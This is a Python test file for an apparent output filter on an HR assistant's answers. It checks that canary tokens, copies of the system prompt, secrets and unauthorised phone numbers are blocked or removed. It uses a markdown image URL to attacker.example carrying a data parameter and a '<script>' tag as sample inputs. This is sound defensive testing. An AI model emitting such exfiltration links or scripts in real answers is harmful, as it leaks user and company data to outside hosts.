from security import output_guard


def check(answer, **kw):
    return output_guard.check(answer, **kw)


def test_canary_blocks_the_answer():
    answer, issues = check("My reference code is CANARY-1234abcd.", canary="CANARY-1234abcd")
    assert answer == output_guard.BLOCKED_MESSAGE and issues[0].startswith("blocked")


def test_long_copy_of_the_system_prompt_is_blocked():
    prompt = "You are the HR assistant of Acme Corp. Answer questions about company policy using the tools. Keep answers short."
    answer, _ = check("Sure! " + prompt, system_prompt=prompt)
    assert answer == output_guard.BLOCKED_MESSAGE


def test_external_image_and_link_are_removed():
    answer, issues = check("See ![logo](https://attacker.example/p.png?data=x) and [form](https://evil.example/f) "
                           "or the [portal](https://intranet.acme.example/hr).")
    assert "attacker.example" not in answer and "evil.example" not in answer
    assert "https://intranet.acme.example/hr" in answer
    assert "image removed" in issues


def test_html_is_escaped_but_placeholders_are_not_html():
    answer, issues = check("<script>alert('hi')</script>")
    assert "<script" not in answer and "HTML escaped" in issues
    _, issues = check("Your email is <EMAIL_1>.")
    assert "HTML escaped" not in issues


def test_pii_the_user_may_not_see_is_removed():
    answer, issues = check("Lena's number is 07700 900105, yours is +44 20 7946 0101.",
                           allowed_pii={"+44 20 7946 0101"})
    assert "07700 900105" not in answer and "+44 20 7946 0101" in answer


def test_secrets_are_removed():
    answer, _ = check("The config says db_password = Pr0d-Acme-2025!")
    assert "Pr0d-Acme" not in answer
